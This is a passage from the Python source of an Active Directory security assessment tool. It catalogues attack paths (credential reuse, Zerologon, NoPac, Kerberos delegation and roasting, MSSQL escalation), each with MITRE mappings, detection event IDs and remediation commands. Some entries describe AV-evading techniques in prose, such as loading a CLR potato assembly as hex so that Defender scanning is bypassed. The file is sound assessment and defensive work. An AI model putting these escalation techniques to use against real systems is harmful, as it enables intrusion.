        category="lateral_movement",
        description="Credential reuse pivot between hosts sharing local admin credentials",
        remediation_complexity="medium",
        remediation_effort=(
            "Deploy LAPS to ensure unique local administrator passwords on every machine. "
            "Rotate local admin credentials on all affected hosts immediately."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078.003",
        mitre_technique_name="Valid Accounts: Local Accounts",
        detection_event_ids=("4624", "4648"),
        bh_cypher_names=("LocalAdminPassReuse",),
    ),
    _entry(
        "localcredreusesource",
        support_kind="context",
        support_reason="Observed host where the reused local credential was recovered",
        compromise_semantics="context_only",
        compromise_effort="none",
        category="context",
        description="Host-to-credential-cluster context edge used for SAM reuse correlation",
        remediation_complexity="medium",
        remediation_effort=(
            "Prevent credential extraction from endpoints by hardening local admin usage, "
            "deploying EDR protections, and reducing local admin privileges."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1003.002",
        mitre_technique_name="OS Credential Dumping: Security Account Manager",
        detection_event_ids=("4688", "4656"),
        bh_cypher_names=("LocalCredReuseSource",),
    ),
    _entry(
        "localcredtodomainreuse",
        support_kind="context",
        support_reason="Observed local credential reused successfully against domain account(s)",
        compromise_semantics="context_only",
        compromise_effort="none",
        category="credential_access",
        description="Credential reuse pivot from local credential material to domain identity",
        remediation_complexity="medium",
        remediation_effort=(
            "Eliminate shared credential patterns between local and domain accounts. "
            "Enforce unique strong passwords and rotate exposed credentials."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078.002",
        mitre_technique_name="Valid Accounts: Domain Accounts",
        detection_event_ids=("4624", "4648", "4768", "4769"),
        bh_cypher_names=("LocalCredToDomainReuse",),
    ),
    _entry(
        "domainpassreusesource",
        support_kind="context",
        support_reason="Observed source user participating in a reused domain password cluster",
        compromise_semantics="context_only",
        compromise_effort="none",
        category="context",
        description="Source principal for password/hash reuse between domain users",
        remediation_complexity="medium",
        remediation_effort=(
            "Eliminate password reuse between domain accounts and enforce unique secrets per identity."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078.002",
        mitre_technique_name="Valid Accounts: Domain Accounts",
        detection_event_ids=("4624", "4768", "4769"),
        bh_cypher_names=("DomainPassReuseSource",),
    ),
    _entry(
        "domainpassreuse",
        support_kind="context",
        support_reason="Observed domain users sharing the same password/hash material",
        compromise_semantics="context_only",
        compromise_effort="none",
        category="credential_access",
        description="Domain account credential reuse pivot through clustered shared secret material",
        remediation_complexity="medium",
        remediation_effort=(
            "Enforce unique random passwords for every domain user and rotate all accounts in the reuse cluster."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078.002",
        mitre_technique_name="Valid Accounts: Domain Accounts",
        detection_event_ids=("4624", "4648", "4768", "4769"),
        bh_cypher_names=("DomainPassReuse",),
    ),
    _entry(
        "hassession",
        support_kind="supported",
        support_reason=(
            "Verified by proving the executing actor administers the session host. "
            "The actions that use the session run as its ScheduledTask and "
            "DumpLSASS follow-up steps."
        ),
        # ACCESS edge (EdgeKind.AUTH): arriving at the session user is NOT
        # ownership — you can only LEVERAGE the session once you have local admin
        # on the host. The actual compromise is a follow-up the session unlocks
        # (ScheduledTask-as-user or DumpLSASS), modelled as a derived self-loop on
        # the session user by _build_implicit_session_followup_overlay. So the
        # semantics is access_capability_only (provides local_admin_session →
        # the follow-up chains), NOT a credential-bearing compromise on its own.
        compromise_semantics="access_capability_only",
        # Abusing a session (schtask-as-user / LSASS dump of the session) needs
        # LOCAL ADMIN on the host. So HasSession chains DIRECTLY off a local-admin
        # access (AdminTo, AllowedToDelegate, Ntlmv1RelayRBCD, ReadLAPSPassword —
        # all access_capability_only → provide local_admin_session), as a sibling
        # of the DumpLSA host bridge — NOT after DumpLSA (a redundant prerequisite)
        # and NOT after a user-level CanRDP/CanPSRemote session (those are
        # context-transparent, so the guard evaluates HasSession against the
        # pre-pivot context, which does not provide local_admin_session).
        source_context_requirement="local_admin_session",
        category="privilege",
        description=(
            "A higher-tier account has a logon session on a lower-tier host (a tiered-admin "
            "violation), exposing its credential for scheduled-task impersonation or "
            "credential theft once the host is locally compromised"
        ),
        vuln_key="da_sessions",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Enforce the ESAE tiered-admin model: deny higher-tier accounts logon rights on "
            "lower-tier hosts, require Privileged Access Workstations for Tier 0, place Tier 0 "
            "accounts in Protected Users, and bind privileged logon to Authentication Policy Silos. "
            "Monitor for any higher-tier session on a lower-tier host."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1053.005",
        mitre_technique_name="Scheduled Task/Job: Scheduled Task",
        detection_event_ids=("4624", "4672"),
        bh_native=True,
        bh_cypher_names=("HasSession",),
        execution_target_access_requirement="computer_reachable",
    ),
    # ── Network exploitation / CVEs ─────────────────────────────────────────
    _entry(
        "zerologon",
        support_kind="policy_blocked",
        support_reason="High-risk / potentially disruptive (disabled by design)",
        category="cve",
        description="Netlogon cryptographic flaw exploitation path",
        source_context_requirement="none",
        vuln_key="zerologon",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Apply CVE-2020-1472 patch and enforce full Secure Channel enforcement "
            "(FullSecureChannelProtection=1 registry key on all DCs)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1210",
        mitre_technique_name="Exploitation of Remote Services",
        detection_event_ids=("4742",),
        bh_cypher_names=("Zerologon",),
    ),
    _entry(
        "nopac",
        support_kind="policy_blocked",
        support_reason="High-risk / potentially disruptive (disabled by design)",
        category="cve",
        description="NoPac domain takeover path",
        # It creates a machine account first (ms-DS-MachineAccountQuota), which
        # takes an authenticated domain account.
        source_context_requirement="user_credentials",
        vuln_key="nopac",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Apply November 2021 Patch Tuesday updates (KB5008380 / KB5008602). "
            "Set ms-DS-MachineAccountQuota=0 to prevent domain users from creating machine accounts."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1068",
        mitre_technique_name="Exploitation for Privilege Escalation",
        detection_event_ids=("4741", "4742", "4768", "4769"),
        bh_cypher_names=("NoPAC",),
    ),
    _entry(
        "printnightmare",
        support_kind="policy_blocked",
        support_reason="High-risk / potentially disruptive (disabled by design)",
        category="cve",
        description="PrintNightmare privileged code execution path",
        vuln_key="printnightmare",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Apply CVE-2021-34527 patch. Disable the Print Spooler service on all DCs. "
            "If DC-side printing is required, enforce Point and Print restrictions via GPO."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1068",
        mitre_technique_name="Exploitation for Privilege Escalation",
        detection_event_ids=("316",),
        bh_cypher_names=("PrintNightmare",),
    ),
    _entry(
        "ms17-010",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        category="cve",
        description="EternalBlue SMBv1 remote code execution path",
        vuln_key="ms17-010",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Apply MS17-010 patch (KB4012212 or later). "
            "Disable SMBv1 on all systems via GPO "
            "(Set-SmbServerConfiguration -EnableSMB1Protocol $false)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1210",
        mitre_technique_name="Exploitation of Remote Services",
        detection_event_ids=NO_NATIVE_EVENT_TELEMETRY,
        bh_cypher_names=("MS17010",),
    ),
    _entry(
        "mseven",
        support_kind="unsupported",
        support_reason="Not implemented yet in ADscan",
        source_context_requirement="none",
        # A coercion primitive over the EventLog Remoting Protocol (MS-EVEN),
        # with no CVE: it sits with PetitPotam, PrinterBug and DFSCoerce.
        category="coercion",
        description=(
            "MS-EVEN (EventLog remoting) coercion path, in which an authenticated user "
            "makes a host authenticate to a server of their choice"
        ),
        vuln_key="mseven",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Harden the relay targets with Extended Protection for Authentication on AD "
            "CS web enrollment, LDAP signing and channel binding on domain controllers, "
            "and SMB signing on servers. Where nothing reads event logs remotely over the "
            "legacy MS-EVEN interface, block it with an RPC filter."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1187",
        mitre_technique_name="Forced Authentication",
        detection_event_ids=("4624", "5145"),
        bh_cypher_names=("MSEven",),
    ),
    # ── Kerberos ────────────────────────────────────────────────────────────
    _entry(
        "allowedtodelegate",
        support_kind="supported",
        support_reason="Kerberos constrained delegation enumeration/exploitation",
        compromise_semantics="access_capability_only",
        source_context_requirement="user_credentials",
        category="delegation",
        description="Abuse AllowedToDelegate paths to impersonate users to delegated services",
        vuln_key="constrained_delegation",
        source_tier_gated=True,
        remediation_complexity="high",
        remediation_effort=(
            "Audit msDS-AllowedToDelegateTo and remove unnecessary delegated SPNs. "
            "Restrict protocol transition (TrustedToAuthForDelegation) to services that require it. "
            "Mark privileged and sensitive accounts as 'Account is sensitive and cannot be delegated'."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558",
        mitre_technique_name="Steal or Forge Kerberos Tickets",
        detection_event_ids=("4769",),
        bh_native=True,
        bh_cypher_names=("AllowedToDelegate",),
    ),
    _entry(
        "allowedtoact",
        support_kind="supported",
        support_reason=(
            "Resource-based constrained delegation (inbound RBCD). The target "
            "computer's msDS-AllowedToActOnBehalfOfOtherIdentity grants delegation "
            "to a trustee (often a group). With a controlled SPN-bearing principal "
            "that is, or can be added, a member of that trustee, S4U2Self+S4U2Proxy "
            "as that principal mints a service ticket against the target impersonating "
            "a privileged user (e.g. a Domain Admin), then an altservice sname rewrite "
            "yields the cifs/http/ldap family. Deterministic. No offline crack."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        source_context_requirement="machine_credential",
        category="delegation",
        description="Resource-based constrained delegation attack path",
        # The populated inbound RBCD STATE (the target computer already carries a
        # msDS-AllowedToActOnBehalfOfOtherIdentity trust) is a CONDITION / backdoor
        # review item like shadow credentials: its presence is worth reviewing
        # regardless of any tier crossing (it may be a legitimate delegation or a
        # planted persistence backdoor), so it is NOT tier-gated. The separate
        # WRITE-right that lets a principal SET this attribute is the
        # ``writeaccountrestrictions`` relation, which is folded into the tier-gated
        # ``excessive_cross_tier_rights`` grouped finding.
        vuln_key="rbcd_configured",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove or clear the msDS-AllowedToActOnBehalfOfOtherIdentity attribute "
            "on the target computer object. Restrict write access to this attribute."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558",
        mitre_technique_name="Steal or Forge Kerberos Tickets",
        detection_event_ids=("4769",),
        bh_native=True,
        bh_cypher_names=("AllowedToAct",),
        is_acl_edge=False,
        requires_execution_context=True,
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        # The host-condition finding the collector actually emits: a self-loop
        # ``UnconstrainedDelegation`` edge on every NON-DC principal carrying the
        # TRUSTED_FOR_DELEGATION flag (the non-DC gate lives in the collector,
        # ``persistence._persist_delegation_steps`` — a DC holds this flag by
        # design, so reporting it would be a tautological false positive). This is
        # the sole producer of the ``unconstrained_delegation`` vuln_key (the dead
        # BloodHound-CE ``coercetotgt`` relation that used to share it was removed
        # once native collection became the only graph source). CONDITION
        # (``source_tier_gated=False``): the weakness is the flag itself,
        # independent of any tier crossing, so it bypasses the tier-jump gate.
        "unconstraineddelegation",
        support_kind="unsupported",
        support_reason="Condition detected from userAccountControl; coercion + TGT capture not auto-executed",
        category="delegation",
        description=(
            "A non-domain-controller account is trusted for unconstrained Kerberos "
            "delegation, so it caches the forwardable ticket of every user that "
            "authenticates to it"
        ),
        vuln_key="unconstrained_delegation",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Remove the TRUSTED_FOR_DELEGATION flag from the host unless it is "
            "operationally required, and migrate the service to constrained or "
            "resource-based constrained delegation scoped to the specific back-end "
            "services it needs."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558",
        mitre_technique_name="Steal or Forge Kerberos Tickets",
        detection_event_ids=("4768", "4769"),
        bh_native=False,
    ),
    _entry(
        "kerberoasting",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason="Extract and crack Kerberos TGS hashes for a target user",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="kerberos",
        description="Offline crack service ticket material for credential recovery",
        vuln_key="kerberoast",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Migrate SPN-bearing service accounts to Group Managed Service Accounts (gMSA). "
            "Where not possible: use 25+ char random passwords, enforce AES encryption, "
            "and restrict SPN-bearing accounts to least privilege."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558.003",
        mitre_technique_name="Steal or Forge Kerberos Tickets: Kerberoasting",
        detection_event_ids=("4769",),
        bh_cypher_names=("Kerberoasting",),
    ),
    _entry(
        "asreproasting",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason="Extract and crack Kerberos AS-REP hashes for a target user",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        source_context_requirement="none",
        category="kerberos",
        description="Offline crack AS-REP material from users without preauth",
        vuln_key="asreproast",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Enable Kerberos pre-authentication on all accounts "
            "(UF_DONT_REQUIRE_PREAUTH must not be set)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1558.004",
        mitre_technique_name="Steal or Forge Kerberos Tickets: AS-REP Roasting",
        detection_event_ids=("4768",),
        bh_cypher_names=("ASREPRoasting",),
    ),
    _entry(
        "timeroasting",
        support_kind="supported",
        execution_determinism="probabilistic",
        support_reason=(
            "ADscan requests MS-SNTP material for machine accounts from a domain "
            "controller and recovers the account password offline. The time-service "
            "review runs it and records the step (recovered, or held and not "
            "recovered); inside a route the recovered credential is reused or "
            "verified again, and the request is not sent a second time."
        ),
        # The technique is the time-service review's (cli/timeroast.py plus the
        # password-recovery outcome seam); a route has nothing of its own to run.
        producer_proven="the time-service password review",
        source_context_requirement="none",
        category="credential_access",
        description="Offline crack MS-SNTP challenge material from machine accounts",
        # CONDITION / roasting finding (``source_tier_gated=False``): like
        # kerberoast and asreproast it bypasses the tier-jump gate. Unlike those
        # two, the ``Timeroasting`` graph edge is emitted ONLY after the machine
        # account password is actually CRACKED (every machine is timeroastable, so
        # emitting on roastability would be unmanageable noise), so this finding is
        # proven-only by construction — it surfaces only for cracked machine
        # accounts, i.e. a confirmed weak / manually-set / non-rotating password.
        vuln_key="timeroast",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Keep automatic machine-account password rotation enabled. Reset or rejoin "
            "computer accounts that were manually assigned weak passwords, and "
            "investigate stale machine passwords that have not rotated in 30 days."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1110.002",
        mitre_technique_name="Brute Force: Password Cracking",
        detection_event_ids=NO_NATIVE_EVENT_TELEMETRY,
        bh_cypher_names=("Timeroasting",),
    ),
    _entry(
        "HasShadowCredentials",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (the object already carries an "
            "msDS-KeyCredentialLink entry). Signing in through it needs the private "
            "key of whoever registered it, which the assessment does not hold, so "
            "the path engine never places it in a route; it is reported as the "
            "existing key credential finding. Not executed as an attack-path step."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="credential_access",
        description=(
            "Existing shadow credentials allow PKINIT authentication "
            "and NT hash retrieval"
        ),
        vuln_key="shadow_credentials_present",
        source_tier_gated=False,
        remediation_complexity="medium",
        remediation_effort=(
            "Audit all msDS-KeyCredentialLink values via LDAP. "
            "Remove unexpected entries. Enable Event ID 5136 auditing on the "
            "msDS-KeyCredentialLink attribute. Deploy Windows Hello for Business "
            "only through sanctioned Group Policy."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1556",
        mitre_technique_name="Modify Authentication Process",
        detection_event_ids=("4768",),
        bh_cypher_names=("HasShadowCredentials",),
        remediation_steps=(
            "Enumerate every object carrying a key credential: "
            "Get-ADObject -LDAPFilter '(msDS-KeyCredentialLink=*)' "
            "-Properties msDS-KeyCredentialLink | "
            "Select-Object DistinguishedName, msDS-KeyCredentialLink",
            "Remove unexpected entries: "
            "Set-ADObject -Identity <DN> -Clear msDS-KeyCredentialLink",
            "Enable DS Access auditing on msDS-KeyCredentialLink (Event ID 5136) "
            "in Default Domain Controller Policy.",
            "Legitimate WHfB entries are created by the DC. Entries from "
            "non-DC principals are suspicious.",
        ),
    ),
    # ── Lateral movement / execution ────────────────────────────────────────
    _entry(
        "adminto",
        vuln_key="cross_tier_local_admin",
        source_tier_gated=True,
        support_kind="supported",
        support_reason="Confirm local admin access via SMB (AdminTo)",
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="lateral_movement",
        description="Administrative access from one principal to a host",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove local administrator rights from non-privileged accounts on target machines. "
            "Deploy LAPS for local admin password management. "
            "Implement tiered access model (PAWs for admin tasks)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1021.002",
        mitre_technique_name="Remote Services: SMB/Windows Admin Shares",
        detection_event_ids=("4624", "4648", "4672", "4663", "5145"),
        bh_native=True,
        bh_cypher_names=("AdminTo",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "sqlaccess",
        vuln_key="cross_tier_sql_login",
        source_tier_gated=True,
        support_kind="supported",
        support_reason="Confirm MSSQL authenticated access (SQLAccess)",
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="lateral_movement",
        description="Authenticated access over MSSQL without confirmed sysadmin-level control",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove unnecessary SQL login access for the identified principal. "
            "Audit Windows-integrated SQL logins and limit who can connect to SQL Server instances."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078",
        mitre_technique_name="Valid Accounts",
        detection_event_ids=("4624", "4720", "4728", "4732", "4756", "15457"),
        bh_cypher_names=("SQLAccess",),
        execution_relation_alias="sqladmin",
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "sqladmin",
        vuln_key="cross_tier_sql_admin",
        source_tier_gated=True,
        support_kind="supported",
        support_reason="Confirm MSSQL administrative access (SQLAdmin)",
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="lateral_movement",
        description="Administrative access over MSSQL control surface",
        remediation_complexity="medium",
        remediation_effort=(
            "Remove sysadmin or db_owner rights from the identified SQL login. "
            "Audit SQL Server logins and Windows-integrated authentication principals."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078",
        mitre_technique_name="Valid Accounts",
        detection_event_ids=("4624", "4720", "4728", "4732", "4756", "15457"),
        bh_native=True,
        bh_cypher_names=("SQLAdmin",),
        execution_target_access_requirement="computer_reachable",
    ),
    # ── MSSQL post-exploitation escalation steps ──────────────────────────────
    # These steps are emitted live during adscan mssql takeover execution.
    # They connect a SQLAdmin node to a SystemCompromise node on the same host.
    # technique_variant (pentester-facing) is stored in evidence; the step
    # relation itself (client-facing) is the same regardless of technique.
    _entry(
        "mssql_seimpersonate_escalation",
        support_kind="supported",
        support_reason=(
            "MSSQL sysadmin with SeImpersonatePrivilege → SYSTEM via CLR potato chain "
            "(GodPotato RPCSS coercion on WS2019, SweetPotato DCOM/BITS on WS2016). "
            "Bypasses Defender write-time scan: assembly bytes loaded as T-SQL hex, no PE on disk."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="privilege",
        description=(
            "The SQL Server service account's SeImpersonatePrivilege allows escalating "
            "to NT AUTHORITY\\SYSTEM on the database server via a CLR stored procedure. "
            "No file is written to disk: the exploit assembly is loaded directly into "
            "SQL Server memory as a hexadecimal literal, bypassing AV write-time scanning."
        ),
        remediation_complexity="medium",
        remediation_effort=(
            "Remove the ability to run operating-system commands through SQL Server: "
            "minimise sysadmin membership, revoke EXECUTE on xp_cmdshell and its proxy "
            "account, and keep xp_cmdshell and CLR integration disabled. Removing "
            "SeImpersonatePrivilege from the service account alone is not sufficient: "
            "the token theft technique still reaches SYSTEM."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1134.001",
        mitre_technique_name="Access Token Manipulation: Token Impersonation/Theft",
        detection_event_ids=("4688", "33205", "15457", "4720", "4728", "4732", "4756"),
        bh_native=False,
        bh_cypher_names=("MssqlSeImpersonateEscalation",),
        execution_target_access_requirement="computer_reachable",
        # Post-ex escalation that runs THROUGH the XpCmdshell RCE channel — must
        # chain only AFTER XpCmdshell on the same host, never directly off the
        # MssqlLinkedServerLateral / SQLAdmin arrival. XpCmdshell is the sole
        # producer of ``mssql_rce_session``.
        source_context_requirement="mssql_rce_session",
    ),
    _entry(
        "mssql_token_theft_escalation",
        support_kind="supported",
        support_reason=(
            "MSSQL sysadmin WITHOUT SeImpersonatePrivilege → SYSTEM via shared logon session "
            "token recovery (Forshaw 2020). The stored service startup token in LSASS retains "
            "SeImpersonatePrivilege even when the process token has been stripped. "
            "Recovery uses SMB loopback named pipe auth: kernel authenticates with stored token, "
            "then GodPotato RPCSS coercion escalates to SYSTEM."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="privilege",
        description=(
            "Even when SeImpersonatePrivilege has been removed from the SQL Server process token "
            "(a common hardening measure), the original service startup token stored in LSASS "
            "retains the privilege. A CLR stored procedure recovers this token via SMB loopback "
            "named pipe authentication (Forshaw shared logon session technique) and escalates "
            "to NT AUTHORITY\\SYSTEM. This bypass is architectural. Removing the privilege from "
            "the process token is insufficient."
        ),
        remediation_complexity="high",
        remediation_effort=(
            "Run the SQL Server service as a dedicated named service account (not NETWORK SERVICE "
            "or LocalSystem) with a fresh, isolated logon session. Ensure the account has the "
            "minimum required privileges and is not shared with other services. "
            "Additionally, consider Windows Defender Credential Guard to protect stored tokens, "
            "and audit SMB loopback connections (\\\\localhost\\pipe\\*) for unusual authentication."
        ),
        can_fully_mitigate=False,
        mitre_technique_id="T1134.001",
        mitre_technique_name="Access Token Manipulation: Token Impersonation/Theft",
        detection_event_ids=("4688", "5145", "33205"),
        bh_native=False,
        bh_cypher_names=("MssqlTokenTheftEscalation",),
        execution_target_access_requirement="computer_reachable",
        # Post-ex escalation that runs THROUGH the XpCmdshell RCE channel — must
        # chain only AFTER XpCmdshell on the same host, never directly off the
        # MssqlLinkedServerLateral / SQLAdmin arrival. XpCmdshell is the sole
        # producer of ``mssql_rce_session``.
        source_context_requirement="mssql_rce_session",
    ),
    _entry(
        "mssql_linked_server_lateral",
        # CONTEXT at execution level — the linked-server hop is not a discrete
        # executable action; it is a SQL-session pivot that the DOWNSTREAM step
        # consumes (the XpCmdshell/escalation step runs its T-SQL "AT [link]").
        # So the execution engine passes through it, exactly like MemberOf /
        # LocalAdminPassReuse (which are also real capabilities marked context).
        # It stays an EdgeKind.AUTH edge + a real finding with its own narrative /
        # remediation (the over-privileged login mapping); only its EXECUTION is
        # subsumed by the next step.
        support_kind="context",
        support_reason=(
            "MSSQL linked server: a login on the source instance runs Transact-SQL "
            "on a second instance through the configured login mapping. The lateral "
            "hop itself is not executed as a standalone action; the downstream "
            "MSSQL execution step (e.g. xp_cmdshell) routes its statement through the "
            "link. The finding is the linked-server login mapping to a privileged "
            "remote account."
        ),
        compromise_semantics="access_capability_only",
        compromise_effort="low",
        category="lateral_movement",
        description=(
            "A SQL Server linked server relationship allows an attacker with sysadmin "
            "access on the source instance to execute arbitrary SQL on a second SQL Server "
            "instance (the linked target). This effectively extends the attack surface: "
            "each linked server hop can be chained with local privilege escalation "
            "(SeImpersonate or token theft) to achieve SYSTEM on additional hosts."
        ),
        remediation_complexity="medium",
        remediation_effort=(
            "Audit and remove unnecessary linked server relationships "
            "(sp_droplinkedsrvlogin / sp_dropserver). "
            "If linked servers are required, restrict the linked server login to the minimum "
            "necessary permissions (avoid sysadmin mapping). "
            "Use Windows Authentication with a dedicated low-privilege service account "
            "rather than 'Be Made Using the Login's Current Security Context'."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1210",
        mitre_technique_name="Exploitation of Remote Services",
        detection_event_ids=("4624", "4648"),
        bh_native=False,
        bh_cypher_names=("MssqlLinkedServerLateral",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "xp_cmdshell",
        support_kind="supported",
        support_reason=(
            "Sysadmin on the SQL instance (directly, or as the mapped sysadmin login "
            "of a linked server) allows enabling and running xp_cmdshell to execute "
            "operating-system commands under the SQL Server service account."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="execution",
        description=(
            "The SQL Server service can execute operating-system commands on its host "
            "when a session holds sysadmin. Any principal that reaches sysadmin on the "
            "instance (a direct sysadmin login, or a linked-server login mapping that "
            "lands as a sysadmin login on the remote instance) can therefore run "
            "commands on the host as the SQL Server service account, a full host "
            "code-execution capability."
        ),
        remediation_complexity="low",
        remediation_effort=(
            "Close the way in first: remove sysadmin from every login that does not "
            "administer the server, map a linked server's remote login to an account "
            "that is not sysadmin, revoke EXECUTE on xp_cmdshell in the master "
            "database, and remove the xp_cmdshell proxy credential where present. "
            "Disabling xp_cmdshell (EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE) "
            "does not stop a sysadmin, who can enable it again at will; keep it "
            "disabled as defense in depth and alert on the change. Run the SQL Server "
            "service under a low-privilege account to limit what a command can reach."
        ),
        # Honest for the FIRST action: removing sysadmin (and EXECUTE / the proxy)
        # from the logins that reach the server closes the route for them. Disabling
        # xp_cmdshell alone would not, and the copy says so.
        can_fully_mitigate=True,
        mitre_technique_id="T1059",
        mitre_technique_name="Command and Scripting Interpreter",
        detection_event_ids=("4688", "15457"),
        bh_native=False,
        bh_cypher_names=("XpCmdshell",),
        execution_target_access_requirement="computer_reachable",
        # XpCmdshell establishes the OS-command RCE channel on the SQL host. The
        # MSSQL SYSTEM-escalation follow-ups (SeImpersonate / token-theft) run
        # THROUGH this channel and are recorded only after it, so they require
        # this produced context — which stops them from chaining directly off the
        # MssqlLinkedServerLateral / SQLAdmin arrival as a sibling of XpCmdshell.
        provides_context="mssql_rce_session",
    ),
    _entry(
        "mssql_openrowset_bulk_read",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (ADMINISTER BULK OPERATIONS on the SQL instance: "
            "sysadmin, the bulkadmin fixed server role, or an explicit grant, "
            "directly or as the mapped login of a linked server). It is a file "
            "read as the SQL Server service account, with no operating-system "
            "command execution, so the path engine never places it in a route; "
            "a non-sysadmin holder is reported as the bulk-operations finding. "
            "Not executed as an attack-path step."
        ),
        compromise_semantics="credential_access_only",
        compromise_effort="low",
        category="collection",
        description=(
            "SQL Server can read the raw content of any file the SQL Server "
            "service account can access on its host, without executing a "
            "single operating-system command. Any principal holding ADMINISTER "
            "BULK OPERATIONS (sysadmin, the bulkadmin fixed server role, an "
            "explicit grant, or a linked-server login mapping that lands on the "
            "same permission remotely) can pull configuration files, backup "
            "files, and scripts off the host and recover any credentials or "
            "connection strings stored in them."
        ),
        remediation_complexity="low",
        remediation_effort=(
            "Revoke the permission from logins that do not need it: "
            "REVOKE ADMINISTER BULK OPERATIONS FROM [login]; "
            "and remove unnecessary membership from the bulkadmin fixed server "
            "role: ALTER SERVER ROLE bulkadmin DROP MEMBER [login]. "
            "Restrict sysadmin membership to the minimum set of accounts, and "
            "run the SQL Server service under a low-privilege account so a "
            "file read through this avenue exposes as little as possible. "
            "For linked servers, map the remote login to a least-privilege "
            "account rather than one with ADMINISTER BULK OPERATIONS or "
            "sysadmin."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1005",
        mitre_technique_name="Data from Local System",
        detection_event_ids=("4663",),
        bh_native=False,
        bh_cypher_names=("MssqlOpenRowsetBulkRead",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "mssql_impersonate_login",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped from the MSSQL impersonation map (IMPERSONATE grant "
            "on a higher-privileged login). Not executed: no attack-path branch or "
            "follow-up runs EXECUTE AS LOGIN, so ADscan never assumes the identity."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="privilege",
        description=(
            "A low-privilege SQL login that has been granted IMPERSONATE rights on a "
            "higher-privileged login (e.g. 'sa') can assume that identity within the "
            "SQL Server session using EXECUTE AS LOGIN. This effectively grants sysadmin "
            "access, enabling xp_cmdshell execution, CLR assembly loading, and all other "
            "sysadmin capabilities, without knowing the target login's password."
        ),
        remediation_complexity="low",
        remediation_effort=(
            "Revoke the IMPERSONATE grant: "
            "REVOKE IMPERSONATE ON LOGIN::[target] FROM [grantee]. "
            "Audit all IMPERSONATE grants with: "
            "SELECT grantee_principal_name, entity_name FROM sys.server_permissions "
            "WHERE permission_name = 'IMPERSONATE'."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1078.002",
        mitre_technique_name="Valid Accounts: Domain Accounts",
        detection_event_ids=("33205",),
        bh_native=False,
        bh_cypher_names=("MssqlImpersonateLogin",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "mssql_trustworthy_db_escalation",
        support_kind="unsupported",
        support_reason=(
            "Detected and mapped (TRUSTWORTHY database owned by a sysadmin). Not "
            "executed: no attack-path branch or follow-up runs EXECUTE AS USER inside "
            "the database, so ADscan never escalates through it."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="low",
        category="privilege",
        description=(
            "A TRUSTWORTHY database owned by a sysadmin account allows any user with "
            "db_owner rights (or EXECUTE AS USER='dbo') to escalate to effective sysadmin "
            "server-wide. When EXECUTE AS USER impersonates the database owner context "
            "inside a TRUSTWORTHY database, SQL Server grants server-level permissions "
            "equivalent to the database owner's server role, giving sysadmin access to "
            "any db_owner in that database."
        ),
        remediation_complexity="low",
        remediation_effort=(
            "Disable TRUSTWORTHY on all non-system databases: "
            "ALTER DATABASE [dbname] SET TRUSTWORTHY OFF. "
            "For msdb, ensure no untrusted users have db_owner rights. "
